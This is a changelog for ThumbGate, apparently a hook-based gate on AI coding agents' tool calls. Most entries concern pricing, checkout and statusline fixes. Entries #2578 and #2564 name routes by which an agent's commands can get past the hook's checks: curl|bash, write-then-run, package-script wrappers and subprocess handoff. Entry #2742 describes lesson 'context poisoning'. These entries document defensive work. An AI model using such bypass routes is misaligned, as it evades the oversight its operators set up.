- [#2746](https://github.com/IgorGanapolsky/ThumbGate/pull/2746) [`cd54bc7`](https://github.com/IgorGanapolsky/ThumbGate/commit/cd54bc75f716ed513a80a3de4113ec005be084f0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add an owned `/install` buyer path that consolidates live ThumbGate distribution surfaces, verified install commands, marketplace status, and the paid Workflow Hardening Diagnostic CTA.

- [#2664](https://github.com/IgorGanapolsky/ThumbGate/pull/2664) [`7d350f1`](https://github.com/IgorGanapolsky/ThumbGate/commit/7d350f1633d0e52bd899693e12bb1db14fdc8ce1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Harden analytics JSON responses against HTML interpretation by adding `nosniff` headers and neutralizing HTML-significant telemetry strings.

- [#2530](https://github.com/IgorGanapolsky/ThumbGate/pull/2530) [`b7b0dda`](https://github.com/IgorGanapolsky/ThumbGate/commit/b7b0ddac90228bb7562c175b77f95764a9a5fc19) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add paid conversion paths to the high-traffic persistent-memory article so readers can move from the free install path into Pro checkout, the workflow diagnostic, or the workflow intake without hunting for pricing.

- [#2770](https://github.com/IgorGanapolsky/ThumbGate/pull/2770) [`e729195`](https://github.com/IgorGanapolsky/ThumbGate/commit/e729195ffc9cbf9baa2c3beada62dbbfc00ec36e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Serve the Hermes founding beta / Leash Pro pricing landing at `/leash-beta` with deploy-verify sentinel coverage.

- [#2742](https://github.com/IgorGanapolsky/ThumbGate/pull/2742) [`db60efd`](https://github.com/IgorGanapolsky/ThumbGate/commit/db60efd31c0e7b254fe247019b5abcaa991e6880) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a retrieval-time superseding filter to lesson retrieval. Same-topic lessons are now collapsed before final selection: duplicates drop to the higher-ranked one, and contradictions (opposite signal on the same rule/topic) keep the most recent — which supersedes the stale one. This prevents "context poisoning," where an agent could be handed two contradictory lessons (e.g. "never force-push" and "force-push is fine") at equal relevance. Conservative by design (distinct lessons are never merged); affects only lesson retrieval, not the hard gate rules.

- [#2753](https://github.com/IgorGanapolsky/ThumbGate/pull/2753) [`f1e5011`](https://github.com/IgorGanapolsky/ThumbGate/commit/f1e501106337c732c014150d30dc0b1a28f16c09) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Trust hardening of the published npm artifact. `verifyLicense()` now only considers `THUMBGATE_`-prefixed env vars as license candidates — it previously scanned every `*_API_KEY` / `*_PRO_KEY` env var, so an unrelated vendor's secret could be picked up as a license key — and its result object no longer carries the raw key value (callers only ever needed the boolean/source). The owner-email allowlist is no longer hardcoded in the shipped bundle: set `THUMBGATE_OWNER_EMAILS` (comma-separated) to classify owner traffic, matching the existing convention in `external-customer-audit`. The near-duplicate `scripts/bot-detector.js` is consolidated into `scripts/bot-detection.js`, which now also exports `classifyVisitor`, `shouldExcludeFromAnalytics`, and `botFilterMiddleware`, with the legacy crawler patterns merged into the unified `BOT_PATTERNS` list.

- [#2751](https://github.com/IgorGanapolsky/ThumbGate/pull/2751) [`4e523cf`](https://github.com/IgorGanapolsky/ThumbGate/commit/4e523cff671e97a86d1dc00be6dee21eb0caf273) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(mcp): stop reinstalling thumbgate@latest on every MCP server launch. The serve entry now fast-starts from the installed runtime and resolves @latest via npx only when the runtime is absent — matching the hook commands. Removes a per-launch blocking `npm install` that could hang or fail server startup on slow/offline networks (agents saw the server / capture "time out").

- [#2724](https://github.com/IgorGanapolsky/ThumbGate/pull/2724) [`5d927e0`](https://github.com/IgorGanapolsky/ThumbGate/commit/5d927e0682936b8eb201133966faf0b6408cdf42) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `npx thumbgate diagnostic` so npm/CLI users can reach the $499 Workflow Hardening Diagnostic intake and checkout paths directly from the package.

- [#2733](https://github.com/IgorGanapolsky/ThumbGate/pull/2733) [`2859021`](https://github.com/IgorGanapolsky/ThumbGate/commit/2859021cbc5f4f1a8fc4aecfda65afd0bbd6a18f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add Memora-style nucleus (top-P) "decide when to stop" filtering to per-action lesson retrieval. Operators can set `THUMBGATE_RETRIEVAL_TOP_P` (or pass `options.topP`) to trim the low-relevance tail so a single dominant lesson isn't padded out to `maxResults` — fewer tokens stuffed into each PreToolUse warning and `retrieve_lessons` call. Off by default (`topP=1.0` is a no-op, so existing behaviour is unchanged). Also fixes the previously dead, mis-normalized `filterTopP` (now scale-free with a `minKeep` floor) and removes a duplicate `calculateRetrievalEntropy` definition.

- [#2669](https://github.com/IgorGanapolsky/ThumbGate/pull/2669) [`99cd471`](https://github.com/IgorGanapolsky/ThumbGate/commit/99cd471ea9ac18230fb5c56c52d0004a3b6ebe53) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Stop reflecting OAuth authorization query parameters into the browser consent page by storing pending authorization requests behind a short-lived opaque nonce.

- [#2671](https://github.com/IgorGanapolsky/ThumbGate/pull/2671) [`02de749`](https://github.com/IgorGanapolsky/ThumbGate/commit/02de749d8471756f1811fa1d5c046d5eb8c70536) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Escape the OAuth consent nonce before rendering it into the hidden form attribute so the hosted connector authorization page remains explicit about its HTML boundary.

- [#2699](https://github.com/IgorGanapolsky/ThumbGate/pull/2699) [`06ff2fe`](https://github.com/IgorGanapolsky/ThumbGate/commit/06ff2fe65b66dfb03e589fc92c025b769566ae4a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Optimize inline brand logo (shield and thumbs-up) size, stroke-width, and transparency inside navigation headers to prevent blurriness and increase contrast on dark themes.

- [#2674](https://github.com/IgorGanapolsky/ThumbGate/pull/2674) [`ee14437`](https://github.com/IgorGanapolsky/ThumbGate/commit/ee1443728d4930b28b66ee50e98d553a08bb2b0d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Patch transitive audit advisories by pinning the Changesets YAML parser and agent-runtime protobuf parser chains to non-vulnerable versions.

- [#2818](https://github.com/IgorGanapolsky/ThumbGate/pull/2818) [`c0d9a06`](https://github.com/IgorGanapolsky/ThumbGate/commit/c0d9a0610dde0c700c92ec9b456369d59c47f04f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix a deadlock that prevented `npm run pr:manage` from ever queuing a PR whose only outstanding check was the merge queue's own. `Trunk Merge Queue (main)` stays `pending` until a PR enters the queue, and `summarizeChecks()` bucketed every check — including that one — so pr-manager refused to submit while "1 quality check is still pending." The guard waited on its own output. Twelve Dependabot PRs sat stuck this way for up to 25 days with all seven required checks green. `config/merge-quality-checks.json` now carries a `selfReferentialChecks` list, and `summarizeChecks()` skips those names. Genuine pending or failing quality checks still block, verified by test.

- [#2527](https://github.com/IgorGanapolsky/ThumbGate/pull/2527) [`7bfe020`](https://github.com/IgorGanapolsky/ThumbGate/commit/7bfe020f0539b0bbfeba34fc3b8493b841165f5c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Reduce pricing-page checkout friction by sending Pro CTAs directly to the confirmed checkout path where Stripe collects email, while preserving bot-safe interstitial protection and adding first-party pricing page/CTA telemetry.

- [#2557](https://github.com/IgorGanapolsky/ThumbGate/pull/2557) [`d6cb6db`](https://github.com/IgorGanapolsky/ThumbGate/commit/d6cb6db89f2251e0f1d5809678153436ee735fa9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Pricing surface hygiene: remove dead `.price-card.team-card` CSS left over from the retired Team tier (no element references it; the Enterprise card uses `.enterprise-card`), and correct the stale `verify-pricing-surfaces` skill so it stops flagging the intentionally plausible-only checkout interstitial as a missing-analytics bug. Prices corrected to $0/$19/$149 and the real checkout health signal (302 → live Stripe) documented.

- [#2642](https://github.com/IgorGanapolsky/ThumbGate/pull/2642) [`2debbb5`](https://github.com/IgorGanapolsky/ThumbGate/commit/2debbb54fca5d4e44d78588e412622148dd800cc) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Complete the Team-tier retirement across the public marketing surface. The buyer-facing pricing page retired the Team tier in favor of Free/Pro/Enterprise ([#2488](https://github.com/IgorGanapolsky/ThumbGate/issues/2488), [#2557](https://github.com/IgorGanapolsky/ThumbGate/issues/2557)), but 50 SEO/comparison/guide pages still advertised the dead `Team $49/seat/mo` tier, and several tests still asserted it as "current." This sweeps every public page from `Team $49/seat/mo` to the live `Enterprise` third tier (keeping `Pro $19/mo or $149/yr`), and updates the page-copy assertions in `seo-guides.test.js` and `competitive-positioning-marketing.test.js` to match.

  Scope note: this is the buyer-facing copy reconciliation only. The dormant Team SKU still wired into the Stripe catalog, the `planId=team` checkout path, and the 24 active `$49` Stripe prices (0 customers ever) are intentionally left untouched here — that billing-infra decommission is a separate change.

- [#2796](https://github.com/IgorGanapolsky/ThumbGate/pull/2796) [`a01ba56`](https://github.com/IgorGanapolsky/ThumbGate/commit/a01ba56113835a7e319e47dc9bfb8a7e3e96116b) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Email the operator when a customer activates ThumbGate Pro locally. The CLI now pings the hosted activation endpoint with the Pro key only as Bearer auth, while the hosted server validates the billing key and sends a secret-safe owner alert containing only a key fingerprint and activation metadata.

- [#2803](https://github.com/IgorGanapolsky/ThumbGate/pull/2803) [`140a761`](https://github.com/IgorGanapolsky/ThumbGate/commit/140a761ac3689ac192c26e9019a7af197da68018) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Route confirmed `/checkout/pro` bypass traffic to the Pro $19/mo Stripe Payment Link instead of the $1 first-failure-rule product, and tighten public conversion copy around the enterprise AI-agent governance buyer.

- [#2805](https://github.com/IgorGanapolsky/ThumbGate/pull/2805) [`d8645e0`](https://github.com/IgorGanapolsky/ThumbGate/commit/d8645e062751965aaf5f69625c750cc1b90cfa21) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Align Pro and Enterprise packaging copy across checkout, pricing, public pages, LLM context, and CLI receipts. Pro is personal recall, dashboard proof, exports, and managed adapters; Enterprise is shared hosted lessons, org visibility, and rollout support.

- [#2759](https://github.com/IgorGanapolsky/ThumbGate/pull/2759) [`dc18cbb`](https://github.com/IgorGanapolsky/ThumbGate/commit/dc18cbb7ea0f25622a46f46e61c2ef8b744db19e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add ThumbGate Pro tier section to README with Stripe payment link. Lists Pro features (team-wide policies, centralized feedback memory, budget monitoring, priority support) and links to the $19/month payment page.

- [#2668](https://github.com/IgorGanapolsky/ThumbGate/pull/2668) [`d7d41ba`](https://github.com/IgorGanapolsky/ThumbGate/commit/d7d41ba76dea393212ae9cd0c56c3123062d5f51) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Route public HTML detail pages through server-built slug allowlists and sanitize forwarded hosts before rendering HTML or OpenAPI metadata.

- [#2662](https://github.com/IgorGanapolsky/ThumbGate/pull/2662) [`0b3b4a1`](https://github.com/IgorGanapolsky/ThumbGate/commit/0b3b4a1801b4b09db2c4a69bfcee4e676e31ba88) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Keep Cloudflare Worker maintenance changes out of the Railway deploy scope while preserving Railway deploys for root runtime dependency and serving-surface changes.

- [#2749](https://github.com/IgorGanapolsky/ThumbGate/pull/2749) [`86ed0cb`](https://github.com/IgorGanapolsky/ThumbGate/commit/86ed0cba7bfa37b707e574eeab51b03977dc5610) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - docs(readme): add a "Who builds ThumbGate — and hiring me" section that routes the repo's qualified readers to the maintainer's freelance/contract availability (payments, AI agents, Android). Repositions ThumbGate's credibility as a lead source per the Option-C monetization analysis; no code or runtime behavior change.

- [#2735](https://github.com/IgorGanapolsky/ThumbGate/pull/2735) [`11585b4`](https://github.com/IgorGanapolsky/ThumbGate/commit/11585b41f2ac5e15c873652eeda1a1f84df39dc9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Never block read-only observability tools on the pending PR-thread-resolution gate. After any PR-branch commit, the gate previously denied every subsequent tool call — including pure reads like `get_business_metrics`, `dashboard`, and `describe_semantic_entity` — with "a git commit was made on a PR branch." That blinded operators to their own revenue/metrics mid-PR while doing nothing for safety (a read cannot advance a readiness claim or mutate state). Read-only tools (sourced from the canonical `readonly` MCP profile) are now exempt; mutating tools and file edits stay gated.

- [#2560](https://github.com/IgorGanapolsky/ThumbGate/pull/2560) [`26a9752`](https://github.com/IgorGanapolsky/ThumbGate/commit/26a9752ac551965f9cf98bd50891993d1632d1d4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Remove internal AI-orchestration files from the public repo after they were called out on Reddit r/devops on 2026-06-06 as "vibe-coded" / bot-like:
  - `.claude/implementation-notes/` — internal decision/postmortem docs leaking founder sentiment + revenue state
  - `.claude/ralph/ATTEMPTS.md` — task list including "ready-to-post for Reddit, HN, Discord"
  - `.github/workflows/ralph-*.yml` + `social-engagement-hourly.yml` — hourly social-posting cadence evidence
  - `docs/marketing/reddit-posts/` — literal draft post copy

  Adds `.gitignore` entries, a pre-commit guard in `.githooks/pre-commit`, and a CI test (`tests/no-internal-orchestration-leaks.test.js`) so these path families cannot be re-introduced. Note: this only prevents future leaks — the content is still in git history; nuclear history-rewrite is a separate decision.

- [#2608](https://github.com/IgorGanapolsky/ThumbGate/pull/2608) [`50e5697`](https://github.com/IgorGanapolsky/ThumbGate/commit/50e569765866e07967924d9981f51c0cb4f6bf75) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Security: redact secrets at capture-time and export-time so ThumbGate never stores or ships a
  credential. Adds a single canonical helper `scripts/secret-redaction.js` (covers Stripe
  `sk_live_`/`sk_test_`/`rk_live_`/`rk_test_`/`whsec_`, AWS access keys, GitHub/Slack/Google/Anthropic/OpenAI
  keys, JWTs, bearer tokens, PEM private-key blocks, and generic `key=value` secret assignments;
  Stripe publishable `pk_live_` keys are intentionally preserved as public).

  It is wired into the conversation-capture writers — `feedback-history-distiller` (the
  `conversation-window.jsonl` writer, which was the incident vector), `lesson-inference` (lesson
  writer), and `self-distill-agent` (run manifest) — so a pasted key is redacted before it lands on
  disk, and into the `export-dpo-pairs` and `export-databricks-bundle` exporters so published/shared
  datasets cannot leak captured secrets (the DPO redaction also cleans the HF preferences split).
  Prompted by a 2026-06-10 incident where a live Stripe `sk_live_` key was found in plaintext in
  `.thumbgate/conversation-window.jsonl`.

  Note: the `feedback-log.jsonl` / `memory-log.jsonl` writers in `feedback-loop.js` are covered at
  the export boundary (both exporters redact when reading them); adding at-rest redaction inside
  `feedback-loop.js` is deferred to a follow-up because that file carries unrelated pre-existing
  SonarCloud findings that would block this security PR's quality gate.

- [#2697](https://github.com/IgorGanapolsky/ThumbGate/pull/2697) [`c25724c`](https://github.com/IgorGanapolsky/ThumbGate/commit/c25724c03b176834234da3d98e99b09adddfb7f6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Refactor Reddit browser notification watch script to reduce cognitive complexity and resolve SonarCloud issues.

- [#2785](https://github.com/IgorGanapolsky/ThumbGate/pull/2785) [`adfbcec`](https://github.com/IgorGanapolsky/ThumbGate/commit/adfbcec83d0e1977dfb566df34b5feb1ba5c48b8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Release 1.27.20 — ship a complete npm tarball.

  Published 1.27.19 was cut from an untracked working directory and omitted 32 files (including `scripts/feedback-sanitizer.js`), which crashed the UserPromptSubmit hook on every prompt. This release publishes the full file set from `main` through CI (tagged, provenance-signed) and includes the pack-integrity regression guard so an incomplete tarball can never publish again.

- [#2773](https://github.com/IgorGanapolsky/ThumbGate/pull/2773) [`6f6b022`](https://github.com/IgorGanapolsky/ThumbGate/commit/6f6b022f550faba6d4c9337d327cb8a2dc63cedf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Remove budget gates from the PreToolUse hook path (self-lockout fix). A stale `~/.thumbgate/budget-state.json` (session_start never reset across sessions) permanently blocked every Bash/Edit/Write call — including the edits needed to repair the gate itself. The hook no longer consults budget gates at all; spend tracking remains advisory-only. `evaluateBudget()` is now advisory by default (deny requires explicit `THUMBGATE_BUDGET_ENFORCE=1`), auto-resets state older than 2× the time cap, and scopes state to a `sessionId` when provided. Regression test `tests/hook-no-budget-lockout.test.js` spawns the real hook with poisoned budget state and asserts it can never block.

- [#2754](https://github.com/IgorGanapolsky/ThumbGate/pull/2754) [`8f28fe4`](https://github.com/IgorGanapolsky/ThumbGate/commit/8f28fe4706b4b7f5c9c71db452cf0dd9f618f5a1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Remove internal operator report, proof-artifact, and memory-log directories from the public repository, and extend the leak gate (gitignore, pre-commit hook, CI test) so they cannot return. Public guide/compare pages and the pro/landing templates now point their evidence links at docs/VERIFICATION_EVIDENCE.md instead of tracked proof-report JSON files.

- [#2559](https://github.com/IgorGanapolsky/ThumbGate/pull/2559) [`d4f6774`](https://github.com/IgorGanapolsky/ThumbGate/commit/d4f6774847d082d40e85cec78c593b1a160c4aec) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore: remove orphaned scripts/feedback-aggregate-stats.js (+ its unit test). The statusline aggregation that ships is feedback-aggregate.js (computeAggregateFeedbackStats); the feedback-aggregate-stats module from PR [#2545](https://github.com/IgorGanapolsky/ThumbGate/issues/2545) was superseded by a parallel implementation that landed concurrently and is referenced nowhere. Dead code removed; bundle file count decreases (within existing ceilings).

- [#2560](https://github.com/IgorGanapolsky/ThumbGate/pull/2560) [`26a9752`](https://github.com/IgorGanapolsky/ThumbGate/commit/26a9752ac551965f9cf98bd50891993d1632d1d4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Repo credibility cleanup wave 1, after Reddit r/devops thread (2026-06-06) called the project out as a "vibe-coded" bot operation. Removes 22 social/marketing/orchestration GitHub workflows (linkedin/reddit/zernio/instagram/video dispatchers, daily-revenue-loop, gtm-autonomous-loop, weekly-social-post, reply-monitor, social-analytics-poll, etc.) and 6 root-level launch-theater markdown files (LAUNCH.md, LAUNCH_NOW.md, LAUNCH_POSTS.md, FIRST_CUSTOMER_BATTLE_PLAN.md, ALL_ENHANCEMENTS_COMPLETE.md, TEST_EVIDENCE_E2E_HYBRID_CLAW.md). Extends the pre-commit guard and CI test to permanently block re-introduction of either path family. Workflow count: 52 → 30. Tracked-line delta: -3164.

- [#2538](https://github.com/IgorGanapolsky/ThumbGate/pull/2538) [`8117974`](https://github.com/IgorGanapolsky/ThumbGate/commit/81179747a7244ae48374bf2cbea85b75b3ab65c5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a shared owned-site revenue assist on high-traffic ThumbGate pages with Pro checkout, workflow diagnostic CTAs, and Plausible abandonment-reason telemetry so buyer objections can be measured before Stripe checkout.

- [#2562](https://github.com/IgorGanapolsky/ThumbGate/pull/2562) [`fa0155f`](https://github.com/IgorGanapolsky/ThumbGate/commit/fa0155f472746f2ba456ea8fa925ee255cb152b8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Tighten public repo hygiene and revenue observability: remove tracked internal agent scratchpads/social automation artifacts, add CI guards against reintroducing them, schedule Stripe checkout diagnostics on main, document canonical analytics/search-console env, and surface Google Search Console generative-AI visibility readiness in the revenue rollup.

- [#2644](https://github.com/IgorGanapolsky/ThumbGate/pull/2644) [`a89d7c9`](https://github.com/IgorGanapolsky/ThumbGate/commit/a89d7c93c338b54a4c003c8bf716b1c504644d5e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Register the diagnostic and workflow sprint tracked offer routes and auto-list guide pages in the sitemap so paid CTAs and AI-search guide pages stay discoverable.

- [#2700](https://github.com/IgorGanapolsky/ThumbGate/pull/2700) [`38ab7d4`](https://github.com/IgorGanapolsky/ThumbGate/commit/38ab7d49b8bd7eb27dd00a670d3f10fe37575dac) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Revert the brand logo assets to the original TG gate monogram design to align with the branding displayed on Stripe checkout pages.

- [#2632](https://github.com/IgorGanapolsky/ThumbGate/pull/2632) [`ddc17f3`](https://github.com/IgorGanapolsky/ThumbGate/commit/ddc17f368e47ee2d8a692b9af363c0df7667c5dd) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Route the sticky workflow-help CTA to intake instead of a blind $499 diagnostic checkout.

- [#2725](https://github.com/IgorGanapolsky/ThumbGate/pull/2725) [`92b7f41`](https://github.com/IgorGanapolsky/ThumbGate/commit/92b7f41505889e76e47645a5909350110291dd1f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Redact `billing:setup` operator keys by default so revenue readback setup no longer leaks live secrets into agent transcripts or shell logs.

- [#2627](https://github.com/IgorGanapolsky/ThumbGate/pull/2627) [`4c533ed`](https://github.com/IgorGanapolsky/ThumbGate/commit/4c533ed7c0af83bf1fdab060c85243d82093655c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Surface the self-improving positioning visibly on the landing page (it was only in structured-data before). The "three steps" section now leads with "Self-improving enforcement" and a subhead clarifying the axis — self-improving for _safety_, not capability: every 👎 compiles into a hard rule, and each rule regression-tests itself so it blocks the repeat, never the safe action.

- [#2523](https://github.com/IgorGanapolsky/ThumbGate/pull/2523) [`e3a2452`](https://github.com/IgorGanapolsky/ThumbGate/commit/e3a2452ca6dafefa9959ed26dd1b3e6e7c21910a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - seo: add canonical PreToolUse / beforeMCPExecution / MCP tool-call gating guide

  Targets the Cycode-owned IDE-security lexicon (`PreToolUse hook`, `beforeMCPExecution`, `beforeReadFile`, `beforeSubmitPrompt`) so ThumbGate occupies the indie/MIT slot beneath funded enterprise vendors in LLM answer-engine citations (Perplexity, ChatGPT, Gemini, Claude, Grok) for buyer-intent queries like "how do I stop Claude Code from running dangerous commands". Verified-absence finding in the 2026-06-05 deep-research report: ThumbGate is currently invisible in awesome-mcp-servers, the General Analysis enterprise guardrails roundup, and the Cycode-anchored category lexicon. This page fills the lexicon gap.

  New route: `/guides/claude-code-pretooluse-hook`. Registered in the seo-gsd build list and the prove-seo-gsd sitemap pin. No new dependencies, no public-bundle-ratchet impact.

- [#2792](https://github.com/IgorGanapolsky/ThumbGate/pull/2792) [`ad57632`](https://github.com/IgorGanapolsky/ThumbGate/commit/ad5763288bbf88d1cc9d771477df857f09ccc787) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add signed-entitlement boundary (the real paid-tier protection). New `scripts/entitlement.js` verifies Ed25519-signed license tokens offline (tier, features, expiry, customer id, key id, signature) against a shipped public keyset; `requireEntitlement(feature)` gates paid features — advisory by default, enforced via `THUMBGATE_ENFORCE_ENTITLEMENTS=1`. The DPO/HuggingFace/Databricks exporters now call the gate. Replaces the bypassable `tg_`/`tg_pro_` prefix check: fake prefix keys and tampered/expired/wrong-key tokens all fail verification (proven in `tests/entitlement.test.js`). The private signing key never ships (hosted billing secret / local gitignored dev key only).

- [#2521](https://github.com/IgorGanapolsky/ThumbGate/pull/2521) [`054c10d`](https://github.com/IgorGanapolsky/ThumbGate/commit/054c10d8224aa847cf9fa7b2d1c142445181e63d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - GEO: `/sitemap.xml` now auto-includes every `public/compare/*.html` comparison page (derived from the filesystem instead of a hand-maintained list, so pages can no longer silently fall out of the sitemap), and the ThumbGate-vs-Rein comparison and Agent Manager landing pages gained FAQPage structured data — making them eligible to surface in AI Overviews / AI Mode and discoverable by AI answer engines on their buyer-intent queries.

- [#2695](https://github.com/IgorGanapolsky/ThumbGate/pull/2695) [`bf739a7`](https://github.com/IgorGanapolsky/ThumbGate/commit/bf739a72ff8f1a2dae434d250ca1357e31434855) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix premium landing page logo rendering and statusline test telemetry timeout.

- [#2564](https://github.com/IgorGanapolsky/ThumbGate/pull/2564) [`5d84509`](https://github.com/IgorGanapolsky/ThumbGate/commit/5d845090e66b07f13a09f5ba98c65e90191cec00) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Harden PreToolUse enforcement against helper-script and package-script bypasses by correlating recent helper writes with later risky execution chains.

- [#2549](https://github.com/IgorGanapolsky/ThumbGate/pull/2549) [`10f8585`](https://github.com/IgorGanapolsky/ThumbGate/commit/10f85858f4e5b751fab55249b17e1ddea3afcd95) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Statusline now aggregates across every live `statusline_cache.json` so the displayed thumbs-up/down reflects the user's true totals instead of whichever folder happens to be cwd. On a host with multiple per-project caches the same product was previously showing 74% / 20% / 0% approval depending on cwd; the aggregated readout is the correct cross-folder total. Cache writes remain per-folder so attribution is preserved; opt out of aggregation with `THUMBGATE_STATUSLINE_AGGREGATE=0`.

- [#2545](https://github.com/IgorGanapolsky/ThumbGate/pull/2545) [`109968c`](https://github.com/IgorGanapolsky/ThumbGate/commit/109968ccd5d180ab188b8a1db60e040c4609bd09) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(statusline): aggregate feedback across all stores so the statusline shows the true cross-project total instead of only the slice for the folder it runs in. Previously the statusline read a single resolved feedback store, so it could show 8👍/0👎 in one repo while ~150 thumbs-down lived in another project's store. Adds a read-only cross-store sum (deduped by feedback id) over the global stores + the active project; opt back to per-folder counts with THUMBGATE_STATUSLINE_SCOPE=project. Capture/write path unchanged.

- [#2554](https://github.com/IgorGanapolsky/ThumbGate/pull/2554) [`dcc8d66`](https://github.com/IgorGanapolsky/ThumbGate/commit/dcc8d66ed9e5004e39ea60f91b87bab147d886ea) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix statusline display showing inflated thumbs counts (e.g. 1152↑/747↓ when the true cross-store total was 727↑/600↓). `scripts/statusline-cache-read.js` was summing `thumbs_up`/`thumbs_down` across every per-folder `statusline_cache.json`, but the canonical global aggregate at `~/.thumbgate/statusline_cache.json` is itself written as the cross-store sum (by `feedback-aggregate.js`). Summing the aggregate plus the per-folder caches counted every event twice. The helper now resolves the highest-priority existing cache and returns its content unchanged.

- [#2558](https://github.com/IgorGanapolsky/ThumbGate/pull/2558) [`e0d4cd1`](https://github.com/IgorGanapolsky/ThumbGate/commit/e0d4cd14918e74b9c71705f267b5767b56044bb8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a true end-to-end test that spawns scripts/statusline-local-stats.js as a child process and proves cross-store feedback aggregation (deduped by id), the project-scope opt-out, and the zero-store case.

- [#2549](https://github.com/IgorGanapolsky/ThumbGate/pull/2549) [`10f8585`](https://github.com/IgorGanapolsky/ThumbGate/commit/10f85858f4e5b751fab55249b17e1ddea3afcd95) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix ThumbGate statusline, dashboard, feedback stats, and local chat reads to aggregate known feedback stores instead of showing only the current folder's slice. The statusline now prefers a global aggregate cache, dedupes feedback by id across active, parent, and global project stores, and keeps a local-only opt-out with `THUMBGATE_STATUSLINE_AGGREGATE=0`.

- [#2522](https://github.com/IgorGanapolsky/ThumbGate/pull/2522) [`3989ee5`](https://github.com/IgorGanapolsky/ThumbGate/commit/3989ee5a545074a3c1a4b7737ff0181bf4da0664) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - ci: wire codex marketplace pack regeneration into sync-version.js

  The codex marketplace pack (`docs/marketing/codex-marketplace-revenue-pack.md`)
  embeds the release version in a `releases/download/v<VERSION>/` URL, but was
  not a `sync-version` target — so every release tripped the
  "checked-in Codex marketplace pack stays in sync with the generator output"
  test (caught on 1.27.3, 1.27.4/1.27.6, would have caught every future bump).

  Fix: add a `POST_SYNC_GENERATORS` step that, after the simple field-level
  version sync, invokes registered regenerator scripts (currently just
  `scripts/codex-marketplace-revenue-pack.js --write-docs`). On `--check` the
  generators are skipped (the existing per-generator test catches drift); on a
  real sync they run and re-emit the pack with the new version. Generator
  failures are logged as warnings, never break the version sync — the
  per-generator test is still the source of truth.

  Live-verified by simulating 1.27.6 → 1.27.7: pack URL auto-updated from
  `v1.27.6/...zip` to `v1.27.7/...zip` and the codex test passes 10/10.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- [#2578](https://github.com/IgorGanapolsky/ThumbGate/pull/2578) [`96f5d11`](https://github.com/IgorGanapolsky/ThumbGate/commit/96f5d117a925039a7ae99134d139cd3a53819521) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `THREAT_MODEL.md` — an honest, public statement of what the PreToolUse hook enforces (policy + observability layer) versus what it cannot contain (execution one layer down: curl|bash, write-then-run, package-script wrappers, subprocess handoff), and the recommended architecture of pairing the policy layer with an OS/sandbox containment boundary. Documents the shipped `stateful-helper-script-bypass` gate as defense-in-depth, not a containment substitute. Answers the r/devops review of the enforcement model.

- [#2703](https://github.com/IgorGanapolsky/ThumbGate/pull/2703) [`306ee02`](https://github.com/IgorGanapolsky/ThumbGate/commit/306ee020bb4514d3fac7f540c5b1bc79edf9f4c0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Repair ThumbGate 1.27.15 plugin distribution metadata across Cursor, Codex, Claude, OpenCode, VS Code, MCP server cards, and public version surfaces. Add a Cursor Marketplace doctor that separates local bundle readiness from public listing approval, document the current non-live Cursor listing truth, reinstall the repo-local Codex plugin at 1.27.15, remove obsolete Zernio-only tests from the aggregate release suite, and add Z.ai helper exports used by the revenue automation smoke checks.

